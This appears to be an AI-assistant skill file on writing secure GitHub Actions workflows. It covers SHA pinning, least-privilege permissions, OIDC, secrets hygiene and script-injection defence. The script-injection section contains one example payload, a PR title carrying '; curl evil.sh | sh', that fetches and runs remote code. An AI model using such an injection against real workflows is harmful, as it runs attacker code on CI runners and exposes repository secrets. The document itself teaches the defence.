---
name: github-actions-workflows
description: Use when writing or reviewing .github/workflows YAML, GHA CI/CD, composite/reusable workflows, OIDC cloud auth, or fixing slow/flaky/insecure Actions (unpinned actions, overbroad permissions).
---
# GitHub Actions Workflows

GitHub Actions is where most modern projects run CI/CD. Misconfigured it is a security hole and a cost center; well-configured it is a force multiplier.

This skill is GitHub-specific. General concepts (stages, gates, artifact promotion, deploy strategies) live in [`deploy-safety`](../deploy-safety) and [`incremental-implementation`](../incremental-implementation).

## Golden rules

1. **Pin third-party actions to a full commit SHA**, not a tag. Tags are mutable; SHAs are not. This includes cross-repo reusable workflows.
2. **Default `permissions:` to read-only**, grant only what each job needs.
3. **Use OIDC for cloud auth** — never long-lived `AWS_ACCESS_KEY_ID` in secrets.
4. **Never run untrusted PR code with write tokens.** The `pull_request_target` event is the classic footgun.
5. **Never put untrusted `${{ }}` expressions inside `run:` scripts** (script injection); pass them through `env:`.
6. **Cache aggressively.** Every second of CI is paid in developer time and actions minutes.
7. **One workflow file per concern.** Giant workflows with 20 jobs are unreadable; small workflows compose cleanly.
8. **Reusable workflows for cross-repo reuse**, composite actions for small DRY blocks, and pass secrets explicitly; `secrets: inherit` hands over every secret, so never use it across orgs and avoid it outside one trusted org.

## File layout

```
.github/
├── workflows/
│   ├── ci.yml                    # push + pull_request: lint, test, build
│   ├── deploy-prod.yml            # workflow_dispatch + push to main: gated deploy
│   ├── security.yml               # schedule + push: scanners, SBOM
│   └── release.yml                # tag: changelog, release, publish
├── actions/
│   └── setup-toolchain/           # composite action, reused across workflows
│       └── action.yml
├── CODEOWNERS
└── dependabot.yml
```

## Minimum-viable CI workflow

The SHAs below were resolved on 2026-12-12 with `git ls-remote --tags https://github.com/<owner>/<repo>.git <tag>` (append `^{}` to the tag for annotated tags). They will age: resolve the current major yourself, or let Dependabot / `pinact` maintain them.

```yaml
# .github/workflows/ci.yml
name: CI

on:
  push:
    branches: [main]
  pull_request:
    branches: [main]

concurrency:
  group: ci-${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

permissions:
  contents: read                  # least privilege at the top level

jobs:
  lint:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1  # v7.0.1
        with:
          persist-credentials: false       # do not leave the token in .git/config
      # pnpm must be installed BEFORE setup-node, or `cache: pnpm` fails
      # ("Unable to locate executable file: pnpm"). `version` may be omitted
      # when package.json declares `packageManager`.
      - uses: pnpm/action-setup@73e46992e05b19abd31f2f3c20e0e7370d762115  # v6.1.1
      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce  # v7.2.0
        with:
          node-version-file: .nvmrc
          cache: pnpm
      - run: pnpm install --frozen-lockfile
      - run: pnpm lint

  test:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    strategy:
      fail-fast: false
      matrix:
        node: ['22', '24']             # use the currently supported LTS lines
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1  # v7.0.1
        with:
          persist-credentials: false
      - uses: pnpm/action-setup@73e46992e05b19abd31f2f3c20e0e7370d762115  # v6.1.1
      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce  # v7.2.0
        with:
          node-version: ${{ matrix.node }}
          cache: pnpm
      - run: pnpm install --frozen-lockfile
      - run: pnpm test --reporter=junit --outputFile=reports/junit.xml
      - uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9  # v7.0.2
        if: always()
        with:
          name: junit-${{ matrix.node }}
          path: reports/junit.xml
          retention-days: 14
```

What the snippet does right: SHA pins with a version comment; top-level read-only `permissions`; `concurrency` cancels superseded PR runs but not `main`; `persist-credentials: false`; setup-action caching (`cache: pnpm`) keyed on the lockfile; `fail-fast: false`; artifacts with explicit retention.

## Triggers and when to use them

| Event | When to use | Risk |
|-------|-------------|------|
| `push` (branches) | Main-branch CI, tag-based releases | Public for forks on `main` |
| `pull_request` | PR CI on code from the PR | Token is read-only for PRs from forks (safe default) |
| `pull_request_target` | **Dangerous.** Run workflow with the repo's token on PR code | Fork author can inject code that runs with your token |
| `workflow_dispatch` | Manual runs: deploy, scheduled one-offs | Require `permissions` that match the action |
| `schedule` (cron) | Nightly security scans, dep updates | Run only on `main`, not forks |
| `repository_dispatch` | External system triggers | Secure the PAT / webhook |
| `workflow_run` | Chain another workflow | Check `github.event.workflow_run.conclusion == 'success'` (plain `success()` does not test the triggering workflow). It runs in the default-branch context with secrets and a write-capable token even when the trigger was a fork PR: treat its artifacts and event fields as untrusted input |

### `pull_request_target` — only when you must

It exists for legitimate cases (labeling, auto-commenting) where you need repo write access on PR metadata. **Do not run PR source code** under this event. If you need to run code for a PR with secrets, use `pull_request` + a safer architecture (staged deployment from main, not from the PR).

## Script injection — untrusted input in `run:`

`${{ ... }}` is expanded into the script text *before* the shell runs. Attacker-controlled fields (PR title/body, branch name, issue and comment bodies, commit messages, `head_ref`) become shell code.

```yaml
# BAD: a PR titled  "; curl evil.sh | sh #  runs on your runner
- run: echo "${{ github.event.pull_request.title }}"

# GOOD: the value reaches the shell as data via an environment variable
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: echo "$PR_TITLE"
```

- Treat every `github.event.*` string and `github.head_ref` as untrusted.
- Prefer a dedicated action or `actions/github-script` with the value as an input over inline shell.
- Use `persist-credentials: false` on `actions/checkout` unless a later step must push.

## `permissions:` — least privilege

Default to read-only at the workflow level. Grant per-job only what is needed.

```yaml
permissions:
  contents: read            # default at workflow level

jobs:
  publish:
    permissions:
      contents: write       # only this job can tag releases
      packages: write       # only this job can publish to GHCR
      id-token: write       # only this job can mint OIDC tokens
    runs-on: ubuntu-latest
```

Reference: [GitHub docs — permissions for GITHUB_TOKEN](https://docs.github.com/actions/security-for-github-actions/security-guides/automatic-token-authentication#permissions-for-the-github_token).

Common patterns: read-only CI `contents: read`; GHCR `packages: write`; release `contents: write`; OIDC `id-token: write`; PR comment `pull-requests: write`.

## SHA-pinning third-party actions

Action tags are mutable. A compromised maintainer or a typosquatted fork can replace `@v4` with malicious code. Pin to full commit SHAs and keep the version in a comment. Never write a SHA you did not resolve: use `git ls-remote --tags https://github.com/<owner>/<repo>.git <tag>`, or the placeholder `<40-char-commit-sha>  # vX.Y.Z` until you have.

Automate the maintenance with Dependabot:

```yaml
# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: github-actions
    directory: /
    schedule:
      interval: weekly
```

Dependabot bumps pinned SHAs and updates the comment. Review each bump: `github/codeql-action` is trusted; a 3-contributor action is not. GitHub-owned runtimes move (the Node 20 runtime is being retired), so a pin several majors old is a defect, not a safe default.

## Secrets hygiene

- Use `secrets.<NAME>` — never hardcode.
- **Use environments** for production secrets. `environment: production` + required reviewers gate deploys behind a human approval.
- Never `echo "${{ secrets.FOO }}"` or pass via command-line arg where it appears in `ps`. Pipe via stdin or set as env var.
- For structured secrets (kubeconfig, JSON), write to a file and redact from logs: `echo "::add-mask::$VALUE"`.
- Reusable workflows: pass only the secrets the callee declares (`secrets: NPM_TOKEN: ${{ secrets.NPM_TOKEN }}`); `secrets: inherit` hands over everything and is only acceptable inside one trusted org.
- Rotate secrets on a schedule. Orphan secrets are landmines.

Prefer OIDC over long-lived secrets (see [references/oidc.md](references/oidc.md)). Where secrets live: [`pass-cli-secrets`](../pass-cli-secrets).

## Concurrency — stop racing and wasting minutes

```yaml
concurrency:
  group: ${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}
```

- Cancel in-flight PR runs when a new push updates the same PR. Saves minutes.
- **Do not** cancel `main` or deploy runs — that can strand half-applied deploys. For deploy workflows use `group: deploy-${{ github.ref }}` with `cancel-in-progress: false`.

## Which reference to load

| Situation | Read |
|-----------|------|
| OIDC to AWS/GCP/Azure, role trust policy | [references/oidc.md](references/oidc.md) |
| Path filters, caching, matrix, composite vs reusable workflows, environments, security scanning, branch protection, speed and cost | [references/patterns.md](references/patterns.md) |

## Anti-patterns

| Anti-pattern | Why it hurts |
|--------------|--------------|
| `uses: some/action@master` or an old pinned major | Mutable, or unmaintained runtime; maintainer compromise = your secrets |
| `permissions: write-all` or no `permissions:` at all | Default permissions are broader than you think |
| `AWS_ACCESS_KEY_ID` + `AWS_SECRET_ACCESS_KEY` as secrets | Long-lived credentials rot and leak |
| `pull_request_target` running code from the PR | Fork can exfil your secrets |
| `${{ github.event.* }}` interpolated in `run:` | Script injection; use `env:` |
| `${{ secrets.FOO }}` via command-line arg | Shows in `ps` and in logs on error |
| `secrets: inherit` to a cross-org reusable workflow | Callee receives every secret |
| `cache: pnpm` without installing pnpm first | Setup step fails |
| Scheduled workflows on forks | Non-maintainers keep running your org's budget |
| `continue-on-error: true` on the main test job | Turns real failures into green checks |
| Deploy logic in inline `run:` blocks | Untested; copy-pasted across workflows |

## Interaction with other skills

- [`deploy-safety`](../deploy-safety) — defines what a safe deploy **is**; this skill implements it on GitHub.
- [`container-image-hardening`](../container-image-hardening) — image build / scan / sign steps land in workflows here.
- [`security-hardening`](../security-hardening) — dependency review, CodeQL, secret scanning.
- [`pass-cli-secrets`](../pass-cli-secrets) — where secrets live.
- [`gh-cli-workflows`](../gh-cli-workflows) — `gh` CLI usage (CLI-side, not YAML).
- [`pr-workflow`](../pr-workflow) — PR workflow and branch protection interact directly.
- [`setup-pre-commit`](../setup-pre-commit) — same hooks can run locally and in Actions for parity.
- [`terraform-iac-expert`](../terraform-iac-expert) — AWS infrastructure changes go through its PR + plan/apply workflow, not ad hoc workflow steps.

## Verification checklist

- [ ] All third-party actions (and cross-repo reusable workflows) pinned to a resolved full commit SHA with a version comment.
- [ ] Top-level `permissions:` is set; per-job tightens as needed.
- [ ] No long-lived cloud keys — OIDC where cloud access is needed.
- [ ] No secrets echoed or passed via command line; no `secrets: inherit` across orgs.
- [ ] No `${{ github.event.* }}` inside `run:`; `persist-credentials: false` on checkout unless pushing.
- [ ] `pull_request_target` is not used, or is used without running PR code.
- [ ] `workflow_run` consumers check `conclusion` and treat inputs as untrusted.
- [ ] `concurrency:` set with a `cancel-in-progress` policy matching the workflow.
- [ ] Cache keys include the lockfile hash; pnpm installed before `cache: pnpm`.
- [ ] Production deploys go through an Environment with required reviewers.
- [ ] Branch protection requires the exact job names; Dependabot enabled for `github-actions`.
- [ ] Scheduled workflows run only on the default branch; artifact retention is set.
